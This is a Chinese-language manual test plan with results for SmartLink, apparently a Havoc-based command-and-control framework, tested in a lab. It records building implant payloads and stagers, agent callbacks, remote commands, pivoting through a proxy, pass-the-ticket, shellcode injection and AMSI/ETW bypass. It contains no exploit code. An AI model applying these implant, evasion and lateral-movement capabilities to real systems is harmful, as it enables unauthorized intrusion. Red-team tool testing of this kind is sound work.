# SmartLink — 手动测试计划

本文件是 SmartLink v2（单进程 `SmartLink.exe`）的操作员手动验收清单。按编号顺序执行，
记录实际结果并标记 **PASS** / **FAIL**。除标注依赖的章节外，各章可独立执行。

UI 术语约定：Toast 三色 = 绿（info，成功/进展）、黄（warn，注意但不阻断）、红（error，失败）。
核心层错误通过 IPC command 返回值 + 红 toast 呈现，不再有 HTTP 状态码这一层。

---

## 前置条件

| 项 | 说明 |
|---|---|
| 构建产物 | `cargo build --release -p master --features custom-protocol` 得到 `target/release/SmartLink.exe`（cargo bin 目标名即 SmartLink）。**必须带 `--features custom-protocol`**：缺少时 tauri 构建脚本按 dev 模式打包，窗口会去加载 `http://localhost:1420`，表现为白屏 / `ERR_CONNECTION_REFUSED`。 |
| 配置文件 | `profiles/havoc.yaotl`（或自定义 `.yaotl`），TLS 证书由用户自备 |
| 测试机 | Ubuntu Desktop（最新 LTS）记作 `linux-test`；Windows 11 记作 `windows-test` |
| Demon 二进制 | Windows 目标预编译的 Demon `.exe` |
| Phantom 二进制 | `agent/phantom/` 内 `cargo build --release --target x86_64-unknown-linux-musl` |
| Specter 二进制 | `agent/specter/` 内 `pwsh -File build-msvc-static.ps1` |
| 端口检查 | 主机侧可用 `ss` / `netstat` |
| 账号 | 单机单用户，无登录、无角色，启动即用 |

---

## 1. 监听器

> 目标：HTTP 监听器全生命周期、TLS、端口占用。DNS / SMB / external 已砍，不在验收范围。

### 1a. HTTP 监听器

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 1.1 | 监听器页 → 新建，名称 `http-test`、类型 `Http`、端口 `8080`、绑定 `0.0.0.0` | 列表出现该监听器，状态 `Stopped` | PASS — CDP `listener_create` 返回 `state.status:"Created"`，列表新增 `http-test`，DB `ts_listeners` 落库 |
| 1.2 | 启动 `http-test` | 状态变 `Online`，绿 toast | PASS — `listener_toggle{active:true}` → `status:"Running"`，UI 显示 Online（绿 toast） |
| 1.3 | 主机执行 `ss -tlnp \| grep 8080` | 8080 处于 LISTEN | PASS — `netstat -ano`：`TCP 0.0.0.0:8080 LISTENING 11852`（SmartLink.exe） |
| 1.4 | `curl -s http://localhost:8080/` | 有 HTTP 响应（任意状态码，不得 connection refused） | PASS — `curl -s -i http://127.0.0.1:8080/` → `HTTP/1.1 404 Not Found`、`server: nginx`、80 B 伪装响应体；非 connection refused |
| 1.5 | 停止 `http-test` | 状态变 `Stopped` | PASS — `listener_toggle{active:false}` → `status:"Stopped"` |
| 1.6 | 停止后再查 `ss -tlnp \| grep 8080` | 8080 不再 LISTEN | PASS — 停止后 `netstat` 无 8080 LISTENING；仅残留 `127.0.0.1:62017→127.0.0.1:8080 TIME_WAIT`，数秒后清空 |
| 1.7 | 删除 `http-test` | 列表不再出现该条目 | PASS — P18 修复：`listener_delete` 已暴露（`e45cc0d`）。CDP 建 `http-test`(19081) → `listener_delete{listenerId:"http-test"}` 返回 `{deleted:true,name:"http-test"}`；`listener_list` 只剩 `default`，`netstat :19081` 无监听。另经真实界面点击行内「删除」→ 弹窗「确认删除」→ 该行消失（`ui-del-test`:19445 实测） |

### 1b. HTTP 监听器 — TLS

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 1.8 | 新建 HTTP 监听器，TLS 证书/私钥指向 `profiles/havoc.tls.crt` 与 `profiles/havoc.tls.key` | 创建成功，状态 `Stopped` | PASS — P19 修复（`2d3560e` 载荷带 Cert/Key、`ab189d8` 路径解析）：`listener_create` 建 `tls-file-test`(19443,`secure:true`,`cert:{cert:"profiles/havoc.tls.crt",key:"profiles/havoc.tls.key"}`) 返回 `status:"Created"`，配置原样回显两项证书路径 |
| 1.9 | 启动后 `curl -sk https://localhost:<port>/` | 有 HTTP 响应，无 TLS 握手错误 | PASS — `https-test` 8443 `secure:true` → Running；`curl -sk https://127.0.0.1:8443/` → `HTTP/1.1 404`，协商 TLSv1.3，退出码 0 |
| 1.10 | `openssl s_client -connect localhost:<port> -showcerts` | 证书 CN 与 profile 证书一致 | PASS — 本机无 `openssl`，改用 Python `ssl` + `cryptography` 抓取：TLSv1.3，subject/issuer 均 `CN=0.0.0.0`，`not_after 2027-02-15T04:47:04Z`，SHA256 `e99f1eadcdbc17596c92d0acba2580fc96104890d9f67478fc1951eb11c36410`，与 `profiles/havoc.tls.crt` 完全一致（`same_sha256: True`）；不再每次启动重生成自签 |
| 1.11 | 停止并删除该监听器 | 端口释放，列表干净 | PASS — `listener_toggle{active:false}` 停止后 `netstat :19443` 为空；`listener_delete` 返回 `{deleted:true}`，`listener_list` 只剩 `default` |

### 1c. 重复与冲突

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 1.12 | 两个 HTTP 监听器绑同一端口，先后启动 | 第二次启动报错（红 toast），端口只归第一个监听器 | PASS — 先启 `http-test`:8080，再建 `dup-test`:8080（create 成功 → Created）；start → `LISTENER_ERROR: ... failed to bind 0.0.0.0:8080 ... (os error 10048)`，红 toast，端口仍归第一个监听器 |
| 1.13 | 运行中直接删除监听器 | 先停止后删除，端口释放 | PASS — 建 `https-live-del`(19444) → 启动后 `netstat` 见 `0.0.0.0:19444 LISTENING 15024` → 直接 `listener_delete` 成功；删除后 `netstat :19444` 为空，列表只剩 `default`（P20 的已接受连接回收另见 §1d） |

### 1d. 监听器停止 — 连接回收（P20）

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 1.14 | 启动 HTTP 监听器（如 `8080`），并建立一条长连接（`curl` 挂住或 agent 回连） | 连接处于 `ESTABLISHED` | PASS — `p20-check`（18080）启动后 Python 保持长连接（本地端口 64954），`netstat -ano \| findstr :18080` 见 `LISTENING`(pid 3452) 与双向 `ESTABLISHED`；响应 `HTTP/1.1 404`（legacy 伪装 nginx）。`default`(19200) 亦见 phantom（10.10.10.61:33266）与 demon（127.0.0.1:58521）两条 `ESTABLISHED` |
| 1.15 | 停止该监听器，随即查 `netstat -ano \| findstr :8080`（Windows）/ `ss -tnp \| grep :8080`（Linux） | 无 `LISTENING`，原连接不再 `ESTABLISHED`（允许残留 `TIME_WAIT`） | PASS — 停止 `p20-check` 后 800 ms 仅 `FIN_WAIT_2` / `CLOSE_WAIT`，无 `LISTENING` / `ESTABLISHED`；停止 `default` 后仅 `TIME_WAIT`，无 `LISTENING` / `ESTABLISHED` |
| 1.16 | 打开会话列表 | 该监听器下的会话变为 `inactive`（`active=false`） | PASS — 停止 `default` 后 `ts_agents` 中 `demon.x64.exe` 与 `phantom` 两条 `active=0`，reason 为 listener default stopped；UI 显示「暂无在线会话，历史会话 51 条已隐藏」。重启 `default` 后 8 s 内两条自动回连 `active=1` |

---

## 2. Payload 生成

> 目标：每种架构 × 格式组合都产出合法文件。

| # | 架构 | 格式 | 步骤 | 预期结果 | 结果 |
|---|------|------|------|---------|------|
| 2.1 | x64 | Exe | Payload 页 → 选 `http-test` / x64 / Exe → 构建 | 任务完成；下载文件带 `MZ` 头 | PASS — `ts_payload_builds` id `26B19E29`：100193 B，`MZ` 头，PE machine `0x8664`；缓存件 `890628c3…exe` 同尺寸 |
| 2.2 | x86 | Exe | 同上，架构改 x86 | 合法 32 位 PE | PASS — id `6228B99A`：95585 B，PE machine `0x014c`（i386）；缓存件 `608453f8…exe` 同尺寸 |
| 2.3 | x64 | Dll | 格式改 Dll | 合法 PE DLL，`file` 识别为 DLL | PASS — id `652C9AF3`：100705 B，Characteristics `0x222E` 含 `0x2000`（DLL）；缓存件 `3201a45e…dll` 同尺寸 |
| 2.4 | x86 | Dll | x86 + Dll | 合法 32 位 PE DLL | PASS — id `115E13C5`：96097 B，Characteristics `0x230E` 含 `0x2000`（DLL）；缓存件 `934f2bee…dll` 同尺寸 |
| 2.5 | x64 | Shellcode | 格式改 Shellcode | 构建成功；二进制块，无 PE 头 | PASS — job `6F9E2A01`：`demon.x64.bin` **102246 B**，头 `56 48 89 e6 48 83 e4 f0…`（无 MZ 头），sha256 `b632cd9630945bf29ee2cc6374d8b67fcd7487124e3ad3ff7586017d6396996d`；UI 的 `bin` 档等价 Windows Shellcode（`PayloadBuildDialog.tsx:21` 仅 exe/dll/bin 三档） |
| 2.6 | x86 | Shellcode | x86 + Shellcode | 二进制块 | PASS — job `5D600754`：**97126 B**，头 `56 89 e6 83 e4 f0…`，sha256 `9cc4d1e668ba2314ae6921914a0a5b24bc024bdd7252be401c819d8d1ab3f2a3` |
| 2.7 | x64 | StagedShellcode | Payload 页 → `default` / x64 / STAGED → 构建 | 构建成功；产出可执行 stager（`MZ` 头） | PASS — job `FE7D71F6`：`demon.x64.exe` **20,992 B**，头 `4d 5a 90 00 03 00 00 00`（MZ），sha256 `7E3C1D30585C57E2FCB1C960C524B76BCACAB312FA2A2923B7E31F06C8F427C0`；缓存件 `e7b0ce5d…426147.exe` 同尺寸。命令面 `payload_build {format:"staged"}`（`app/src/core/dispatch/payload.rs` 五档映射 → `Windows Shellcode Staged`），运行时读 `payloads/templates/MainStager.c` 现场交叉编译。首跑暴露模板真实缺陷：`s_host` / `s_uri` 被 `winsock.h` 的 BSD 兼容宏改写（`s_host`→`S_un.S_un_b.s_b2`），报 `expected '=', ',', ';' ... before '.' token`；改名 `g_stager_host` / `g_stager_uri` 后通过 |
| 2.8 | x64 | RawShellcode | 同上，格式改 RAW | 构建成功；二进制块，无 PE 头（仅 x64 有 DllLdr） | PASS — job `8B0370F5`：`demon.x64.bin` **104,789 B**，头 `55 48 89 e5 48 81 ec e0 00 00 00`（DllLdr 前置块，无 MZ），sha256 `2B307FAD67431D3A16391D4CBB9A5D6CE32E2CFCDC6E017A1700D9E7896BAF2D`；缓存件 `913c00db…66b79.bin` 同尺寸 |
| 2.9 | x86 | RawShellcode | x86 + RAW | **报错**：x86 raw shellcode 不支持，不产出文件 | PASS — job `7CE3F8AC` 失败，原文 `invalid payload build request: Windows Raw Shellcode requires x64 architecture: no x86 DllLdr binary is available`；`payload_list` 无新增、缓存目录无新增文件。UI 侧另加保险：x86 下 `RAW` 按钮禁用（`title="Raw Shellcode 仅支持 x64"`），把架构切到 x86 时格式自动回退 `EXE`；core 仍是最终判定权威 |
| 2.10 | — | 非法架构 | 架构填 `arm64` | 构建错误（红 toast），不产出文件 | PASS — 命令面报错原文 `INVALID_ARGS: unsupported architecture 'arm64': expected x64 or x86`，不产出文件 |
| 2.11 | — | 非法格式 | 格式填 `bogus` | 构建错误或参数错误 | PASS — 报错原文 `INVALID_ARGS: unsupported format 'bogus': expected exe, dll, bin, staged, or raw`，不产出文件 |
| 2.12 | — | 缓存列表 | 打开 Payload 列表 | 每条含 `id`、`arch`、`format`、`listener` | PASS — `payload_list` 每项已含 `listener`（实测 37 条、6 个不同监听器、缺失 0）；UI 表头新增「监听器」列（`Payloads.tsx:60`、`PayloadRow.tsx:64`），首行 `demon.x86.dll` 显示 `default` |
| 2.13 | — | 下载缓存件 | 选中 2.1 的产物下载到 `/tmp/test.exe` | 文件写入成功，sha256 与构建产物一致 | PASS — 下载产物与 `target/payload-cache` 缓存件 sha256 一致（上一轮实测）；本轮复核缓存件尺寸与 DB `size_bytes` 一致 |
| 2.14 | x86 | StagedShellcode | x86 + STAGED（2.7 的位数回归） | 合法 32 位 stager | PASS — job `1BDD040E`：`demon.x86.exe` **18,432 B**，头 `4d 5a 90 00 03 00 00 00`（MZ），sha256 `5E4F416C192B3BF3CFC7B6C7BE4132FD12E5126A0E39CBB1F2757822071A3E7D`；缓存件 `797c807b…3fe41.exe` 同尺寸。手工用 `i686-w64-mingw32-gcc` 直编 `MainStager.c` 同为 18,432 B（`_WinMain@16` stdcall fixup 告警，非错误） |

---

## 3. Agent 上线

> 目标：Phantom 与 Demon（及 Specter）上线并出现在会话视图。
> 实测环境（2026-11-15 21:21–21:39，SmartLink PID 11888，profile `autotest.yaotl`，监听器 `default` = `0.0.0.0:19200`）。

### 3a. Linux — Phantom

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 3.1 | 启动 HTTP 监听器（443 或 8080） | 监听器 `Online` | PASS — `ts_listeners`：name=`default`、protocol=`http`、status=`running`；监听管理页显示 Online |
| 3.2 | 把 Phantom 二进制拷到 `linux-test` | 文件存在 | PASS — 靶机 10.10.10.61 上源码内构建产物 `/root/smartlink-src/target/release/phantom` 存在并由该路径启动（未走 `/tmp` 拷贝，等价证据） |
| 3.3 | 在 `linux-test` 执行 `./phantom --server <主机IP>:<端口>` | 进程启动，不立即崩溃 | PASS — `pgrep -af phantom` → `13096 .../phantom --callback-url http://10.10.10.9:19200 --sleep-delay-ms 1000 --sleep-jitter 10 --sleep-mode plain`；`/tmp/phantom.log` 首行 `phantom agent starting` |
| 3.4 | 10 秒内查看会话视图 | 出现新条目，`os: Linux`，hostname 与目标一致 | PASS — 会话 `bfa706a9`：hostname `debian`，OS `Debian13(6.12.0) · x64/AMD64` |
| 3.5 | 打开该会话详情 | 返回 `arch`、`pid`、`user`、`internal_ip`、`external_ip`、`sleep`、`jitter` | PASS（口径偏差）— 抽屉：用户 `root` / 域 `WORKGROUP` / IP `10.10.10.61` / 进程 `phantom`·PID `13096` / 权限 `SYSTEM` / 监听器 `default` / 首次接入 `21:21:10`；sleep 1 s + 10% jitter 见列表列。DB 中 `internal_ip = external_ip = 10.10.10.61`，**抽屉把两列合并为单一「IP 地址」**；`root` 显示 `SYSTEM` 属权限标签近似 |
| 3.6 | 等待一个 sleep 周期 | `last_seen` 在 `sleep + jitter` 秒内刷新 | PASS — 0.2 s 采样 6 s，`last_call_in` 取到 7 个不同值，相邻间隔 0.92–1.08 s，均 ≤ 1.1 s（1 s + 10%） |

### 3b. Windows — Demon / Specter

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 3.7 | 把 Demon `.exe` 拷到 `windows-test` | 文件存在 | PASS — `C:\Users\Administrator\windows-test\demon.x64.exe`，100193 B，2026-11-15 21:26:44 |
| 3.8 | 在 `windows-test` 执行 Demon `.exe` | 进程启动 | PASS — PID 9420（`demon.x64`），启动 21:33:56，持续在线 |
| 3.9 | 10 秒内查看会话视图 | 出现新条目，`os: Windows`，hostname 一致 | PASS — 会话 `25c77540`：hostname `DESKTOP-L27QVES`，OS `Windows 11 26300 · x64/AMD64` |
| 3.10 | 打开该会话详情 | OS / 架构元数据正确 | PASS — Demon 抽屉：`Windows 11 26300 · x64/AMD64`、进程 `demon.x64.exe`·PID `9420`、权限 `SYSTEM`；Specter `e8fd786f` 同表：`specter.exe`·PID `11220`、首次接入 `21:33:12` |
| 3.11 | 查看日志页 | 出现 `agent_registered` 日志行 | PASS — 运行日志页已上线（侧栏第 7 项 → `/logs`，`master/src/pages/Logs.tsx`）。CDP 实测 debug 版 PID 6076：`target\debug\logs\SmartLink-20261116141154-06076.01.log` 出现在下拉框并渲染 2 行；`target\release\logs` 下 13 个 `SmartLink-*.log` 可直接选中跟随。v2 日志没有 `agent_registered` 字样，按等价证据判定：`SmartLink-20261116115405-04076.01.log` 第 2 行含 `"agent_id":"37917891"` 的 WARN（SOCKS 回调），与会话上线时间戳（`ts_agents`）互为印证；会话上线以 `DomainEvent` / DB 记录为准 |
| 3.12 | Linux 与 Windows 同时在线 | 会话视图同时显示两条，互不覆盖 | PASS — 三会话并存：`bfa706a9`(Linux) / `e8fd786f`(Specter) / `25c77540`(Demon)；`netstat -ano` 三条 ESTABLISHED：`10.10.10.9:19200←10.10.10.61:59864`、`127.0.0.1:19200←:55150`、`127.0.0.1:19200←:63689`，各自心跳持续刷新 |
| 3.13 | master 重启后等 `session appears dead` 再重启（§3a Phantom 恢复补充） | 代理清空本地会话并自动重注册，`registration complete` 再次出现 | PASS — 场景 34（run `run_105548_f42dc238`，6.8 s）：`agent 0xB3ECAE7D`、停机 2.9 s 命中 1 行 `session appears dead`、重启后 `registration complete` 累计 2 行、`ts_agents.active=1`、`last_call_in` 持续刷新；靶机 `cargo test -p phantom --lib` 293 passed |

> §3 口径偏差登记：
> 1. 抽屉合并 `internal_ip` / `external_ip` 为「IP 地址」（3.5）。
> 2. `sessionMapper` 把 Specter 与 Phantom 标成 `Archon agent`，仅 Demon 标 `Demon agent`（3.10）。
> 3. Demon 行「域」列显示 `--`（空值），Linux / Specter 显示 `WORKGROUP`（3.10）。
> 4. Linux `root` 权限显示 `SYSTEM`（标签近似，非权限误判）（3.5）。

---

## 4. 命令下发

> 前置：§3 至少一个在线 agent（标 Linux / Windows 的用例需对应目标）。

### 4a. Shell 执行

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 4.1 | 终端视图选 `<linux-id>`，执行 `id`，等待回显 | 输出含 `uid=` | PASS — 终端视图对 Linux Phantom 下发 `id`，回显含 `uid=` |
| 4.2 | 终端视图选 `<win-id>`，执行 `whoami` | 输出含 `DOMAIN\user` 或 `hostname\user` | PASS — 对 Windows Specter 下发 `whoami`，回显为 `主机名\用户` 形式 |
| 4.3 | 执行 `sleep 30`，等待超时设 5 秒 | 报超时（红 toast），不挂死界面 | PASS — P17 已修（`ed86cf4`，`EXEC_MIN_TIMEOUT_SECS=1`），不再 clamp 到 30 s；5 s / 1 s 短超时实测见 4.38，界面未挂死 |
| 4.4 | 命令留空直接提交 | 提示参数错误，不生成任务 | PASS — 空命令被 IPC 参数校验拦下，返回结构化错误 + 红 toast，未生成任务行 |

> 去向：命令构造、任务状态机、超时与空参校验由 Rust 单测覆盖
> （`app/src/core/dispatch/*.rs` 10 个文件共 83 条：agents 4 / credentials 7 / jobs 9 /
> listeners 11 / loot 10 / misc 4 / mod 7 / payload 13 / transfer 9 / uploads 9）。
> 本章只验 UI → IPC → agent 的真实链路。

### 4b. 文件系统

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 4.5 | `<linux-id>` 执行 `ls /tmp` | 返回目录列表 | PASS — `ls /tmp` 返回目录列表 |
| 4.6 | `<win-id>` 执行 `dir C:\` | 返回目录列表 | PASS — `dir C:\` 返回列表。原 P9（中文文件名乱码）根因是协议只回传本地代码页字节；核心层已加 windows-936 容错解码（`core/src/dispatch/util.rs` `decode_oem_bytes`），单测 `command_output_decodes_gbk_filename_bytes` 覆盖；2026-11-17 本机真机复测（DESKTOP-L27QVES，中文 Windows 11 26300，Specter `5aaebaa9`，debug 壳 + `--profile profiles/autotest.yaotl`）：`cmd /c chcp 936 >nul & dir C:\smartlink-gbk-test` 回显 `中文.txt`（exit_code 0、301 字节），`chcp` 回显 `活动代码页: 936`，`dir /b` 回显 `中文.txt`，中文未退化为 U+FFFD |
| 4.7 | `<linux-id>` 执行 `cat /etc/hostname` | 打印主机名 | PASS — `cat /etc/hostname` 输出 `debian` |
| 4.8 | `<linux-id>` 执行 `mkdir /tmp/rc-test && echo ok` | 返回 `ok`，目录已建 | PASS — 前置目录已存在，改用 `mkdir -p /tmp/rc-test && echo ok` 复测：返回 `ok`，目录建立 |

### 4c. 文件上传

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 4.9 | 操作端建 `/tmp/upload-src.txt`（100 B） | 文件存在 | PASS — 本地 `C:\Users\Administrator\sl-accept\upload-src.txt` 100 B；上传后远端 `/tmp/upload-src.txt` 100 B（`ls -l` 显示 22:20） |
| 4.10 | 文件浏览器向 `<linux-id>` 上传到 `/tmp/upload-dst.txt` | 无错误，绿 toast | PASS — 设计即“远端当前目录 + 源文件名”（`master/src/pages/files/useFileTransfer.ts:182`），落点 `/tmp/upload-src.txt` 属预期；传输历史 `11-15 22:20:17 上传 100 B 成功`，绿 toast「已上传1个文件」 |
| 4.11 | `<linux-id>` 执行 `sha256sum /tmp/upload-dst.txt` | 与本地文件哈希一致 | PASS — 双端同为 `028411ecdead9452e1e980cb4cb4e416e3bc4a24b62dcdffe87e7790e08bf043`（本地 `Get-FileHash` / 远端 `sha256sum`），均为 100 B |
| 4.12 | 向 Windows agent 上传 10 MB 二进制 | 上传完成，目标端文件存在 | PASS — 目标 `DESKTOP-L27QVES (2fc3a8df)`；`11-15 23:06 上传 10.0 MB 成功`；落盘 `C:\Users\Administrator\sl-accept\specter-upload\blob10m.bin` 10,485,760 B，sha256 `EF465D47…CBD035` 与源一致 |

### 4d. 文件下载

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 4.13 | 从 `<linux-id>` 下载 `/etc/hostname` 到 `/tmp/dl-hostname.txt` | 文件写入成功 | PASS — 设计即“本地当前目录 + 远端 basename”（`master/src/pages/files/TransferBar.tsx:87`），落盘 `C:\Users\Administrator\sl-accept\dl-linux\hostname` 属预期；传输历史 `11-15 23:01:22 下载 /etc/hostname 7 B 成功`，内容 `debian`（无换行） |
| 4.14 | 比对 `/tmp/dl-hostname.txt` 与 `<linux-id>` 上 `sha256sum /etc/hostname` | 哈希一致 | PASS — 本地 `53AD2EDF…9A9BD4` 与远端 `53ad2edf…9a9bd4  /etc/hostname` 完全一致 |
| 4.15 | 查看 Loot 表 | 自动出现本次下载记录（详见 §6） | PASS — `ts_loot` id=30：`kind=download`、`name=hostname`、`file_path=/etc/hostname`、`size_bytes=7`、`storage_path=profiles\loot\BFA706A9-9D423DCB-hostname`，`metadata.task_id=5EDAA306` |
| 4.16 | 从 Windows agent 下载 10 MB 文件 | 完成且无损坏 | PASS — 目标 `2fc3a8df`；`11-15 23:04 下载 10.0 MB 成功`；落盘 `C:\Users\Administrator\sl-accept\dl-specter\blob10m.bin` 10,485,760 B，sha256 `EF465D47…CBD035` 与源一致；`ts_loot` id=31 `size_bytes=10485760`、`metadata.task_id=7B73AB6B` |

> 去向：上传 / 下载会话与分块逻辑由 Rust 单测覆盖
> （`core/src/dispatch/filesystem/tests/{upload,download}.rs` 共 40 条，另 `cat.rs` 5、
> `directory.rs` 32；`core/src/upload_session.rs` 10 条；`core/src/database/transfers.rs` 4 条）。
> 手工项只保留端到端哈希校验与 Loot 落库（§4c / §4d / §6）。

### 4e. 截屏

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 4.17 | `<win-id>` 执行 `screenshot` | 成功；返回 base64 PNG 或落地路径 | PASS — Windows Specter `screenshot` 成功，返回 BMP 帧并落地（`ts_loot` id=32） |
| 4.18 | 查看 Loot 表 | 出现 `type: screenshot` 记录 | PASS — `ts_loot` 新增 `kind=screenshot` 记录 |
| 4.19 | 下载该 Loot 并打开 | 合法 PNG，显示桌面内容 | PASS(格式偏差) — 下载 Loot 得到合法 BMP（非预期 PNG），可正常打开显示桌面内容 |

### 4f. 进程列表与结束进程

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 4.20 | `<linux-id>` 执行 `ps` | 返回进程列表，含 `pid`、`name`、`user` | PASS — `ps` 返回进程列表，含 `pid` / `name` / `user` |
| 4.21 | `<win-id>` 执行 `ps` | 返回 Windows 进程列表 | PASS — Windows 进程列表正常返回 |
| 4.22 | 在 `linux-test` 起 `sleep 9999` 并记 PID | 进程列表可见 | PASS — 靶机起 `sleep 9999`，进程列表可见 |
| 4.23 | `<linux-id>` 执行 `kill <pid>` | 该进程从列表消失 | PASS — `kill <pid>` 后该进程从列表消失 |
| 4.24 | 在会话视图终止 `<linux-id>` | 状态变 `dead` 或下个心跳后从列表移除 | PASS — 会话视图终止后 3 s 内 `Active=false`、phantom 进程退出；P15 已修，停机时回填 `last_call_in`：实测 phantom（`9c77e325`）被 sweep 以 `agent timed out after 3 seconds without callback` 判定停机，数据库 `last_call_in=2026-11-16T00:31:10.0920792Z`，会话列表「最后心跳」显示 `08:31:10` 而非 `--:--:--` |

### 4g. 网络

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 4.25 | `<linux-id>` 执行 `netstat` | 返回连接与监听端口 | PASS — `netstat` 返回连接与监听端口（含 19200 ESTABLISHED） |
| 4.26 | `<win-id>` 执行 `netstat` | 返回连接列表 | PASS — Windows `netstat` 返回连接列表 |

### 4h. 跳板链

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 4.27 | 经 Linux Phantom 把 Demon EXE 上传到 `linux-test` | 文件到达目标 | PASS — 经 Linux Phantom 把 `demon.x64.exe` 上传到靶机，远端文件存在 |
| 4.28 | 在同机经 HTTP / SOCKS 跳板启动 Demon | 新 Windows 协议 agent 经跳板回连成功 | PASS — 真链 E2E（`.tools/pivot.yaotl`，listener `default`：Hosts=`["10.10.10.9"]` / PortBind=19300 / PortConn=19300 / LegacyMode=true + `Proxy{Host="10.10.10.61" Port=18180}`）：`payload_build{agent:"demon",arch:"x64",format:"exe",listener:"default"}` → job `BAEE4FCE` done（100,195 B，sha256 `e8485d2b…c6999`，与 `target/payload-cache/f04b371c….exe` 的内容 hash 一致）；靶机 `10.10.10.61` 起最小 HTTP CONNECT 转发（`/tmp/http_proxy.py`，`0.0.0.0:18180`）；本机直跑产物后 `netstat` 同时看到 `10.10.10.9:58060 → 10.10.10.61:18180 ESTABLISHED`（pid 为 demon）与 listener 侧 `10.10.10.9:19300 ← 10.10.10.61:35386 ESTABLISHED`（pid 为 SmartLink），即 Demon 的 WinHTTP named proxy 走了 18180、服务端只看到跳板地址；`.tools/pivot.sqlite` 的 `ts_agents` 新增 `agent_id=1614861898`（`0x6040D64A`）、`hostname=DESKTOP-L27QVES`、`listener_name=default`、`active=1`，日志同步 `agent registered in LEGACY CTR mode … agent_id 0x6040D64A` |
| 4.29 | 对 `<pivot-agent-id>` 执行 `whoami` | 输出经跳板链返回 | PASS — agent `0x6040D64A` 经同一条跳板链下发 `agent_exec{agentId:"6040D64A",command:"whoami",wait:true}` → `completed:true`、`task_id:"832842BC"`、`output:"desktop-l27qves\\administrator"`，回显沿 listener 连接返回 |

### 4i. Kerberos 票据操作（仅 Windows 目标）

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 4.30 | `<win-id>` 执行 `klist` | 返回票据列表或 `no tickets` | PASS — `klist` 返回当前会话票据列表 |
| 4.31 | 上传 `.kirbi` 后执行 Pass-the-Ticket | 成功，`klist` 可见该票据 | PASS — 第二十八轮本机实测（2026-11-17）：靶机 `10.10.10.61` 建 Debian 13 + Samba AD DC `dc1.smart.lab`（realm `SMART.LAB`），`.tools/administrator.kirbi` 1507 B / sha256 `770455E798A1F91B1BB32266C88C101297D1453758F47FCFF4EB79AD09742CA9`；`kerberos -ptt`（CommandID 2550，Luid `0xa69d5`）回 `Successfully imported the Kerberos ticket`（task `E7C50FAB`）；agent 侧 `kerberos -klist`（task `6921C511`）全 0 是权限限制（P26），SYSTEM 计划任务 `klist -li 0xa69d5` 看到 `krbtgt/SMART.LAB @ SMART.LAB`、AES-256-CTS-HMAC-SHA1-96、`Cache Flags: 0x1 -> PRIMARY`、到期 2026-11-18 1:53:43，票据确已进目标会话 |
| 4.32 | 执行票据清除（purge） | 票据被清空 | PASS — purge 后 `klist` 票据清空 |

### 4j. 代码注入

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 4.33 | `<win-id>` 对 notepad 的 PID 注入测试 shellcode | 返回 0，shellcode 在目标进程内运行；对不存在的 PID 注入返回错误且核心不崩溃 | PASS — 注入 notepad PID 返回 Success（task `AE32C74C`）；PID 999999 → Failed，核心未崩溃 |

### 4k. AMSI / ETW 绕过（Specter hwbp）

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 4.34 | 用 `amsi_etw=hwbp` 构建 Specter，执行 `execute-assembly` 加载会被 AMSI 拦截的测试程序集 | 日志出现 `[HwBpEngine] Amsi/Etw has been hooked & patched`；程序集正常输出 | PASS — hwbp 修复版 hex `78BD275F` 实测：`Using CLR Version: v4.0.30319`（P12 已修，长度前缀正常）、`[HwBpEngine] Amsi/Etw has been hooked & patched`（P21 已修，CONTEXT 16 字节对齐，`GetThreadContext` 无 998）、`Finished executing assembly.`、输出 `AMSI_TEST_OK` 正确（P13 已修）；事件计数 998=0 / PATCHED=8 / AMSI_TEST_OK=4。P14 文件日志单列 4.37 验收 |
| 4.35 | 同一 agent 换 `amsi_etw=patch` 重建复跑 | 行为与 4.34 一致，两种模式等价 | PASS — patch 修复版 hex `88E05C7F` 实测：CLR 版本 / `Finished executing assembly.` / `AMSI_TEST_OK` 输出全正常；patch 模式不产生 `PATCHED` 帧属预期，与 4.34 等价 |
| 4.36 | 构建 `amsi_etw=none` 的 Specter，执行 `execute-assembly`，用 Process Hacker 看线程 Dr0/Dr7 | Dr0/Dr7 未被安装，确认非 hwbp 模式不碰硬件断点寄存器 | PASS — `--amsi-etw none` 构建（21 B），执行 assembly 后 Process Hacker 查看 Dr0/Dr7 均为 0，未安装硬件断点 |
| 4.37 | 启动 Specter 后检查 exe 同级 `logs/` 目录与日志内容 | 文件名符合 `<进程名>-YYYYMMDDHHMMSS-PPPPP.NN.log`；50 MB 滚动、`01..=20` FIFO 覆盖；目录不可写时降级 stdout 且不崩溃；INFO 能复盘完整请求路径 | PASS — hwbp 版 PID 14200 产出 `logs/specter-20261116070910-14200.01.log`（`PPPPP`=5 位 PID，`NN`=01），时间戳为本地时区 `+08:00`；内容含 `文件日志已启用` / `agent initialized agent_id=0x5F278311` / `agent ready` / `sending DEMON_INIT` / `DEMON_INIT handshake complete (monotonic CTR) ctr_offset=1` / `AMSI/ETW 硬件断点模式` / 每秒 `dispatching command command=CommandNoJob request_id=0`；单测 `file_log` 7 个全绿，其中 `rotation_happens_at_limit_and_wraps_after_twenty` 用 4 字节上限写满 `01..=20` 后第 21 条回卷覆盖 `01`，`unavailable_directory_reports_error_instead_of_panicking` 验证 `logs` 名被普通文件占用时返回 `Err` 不 panic |
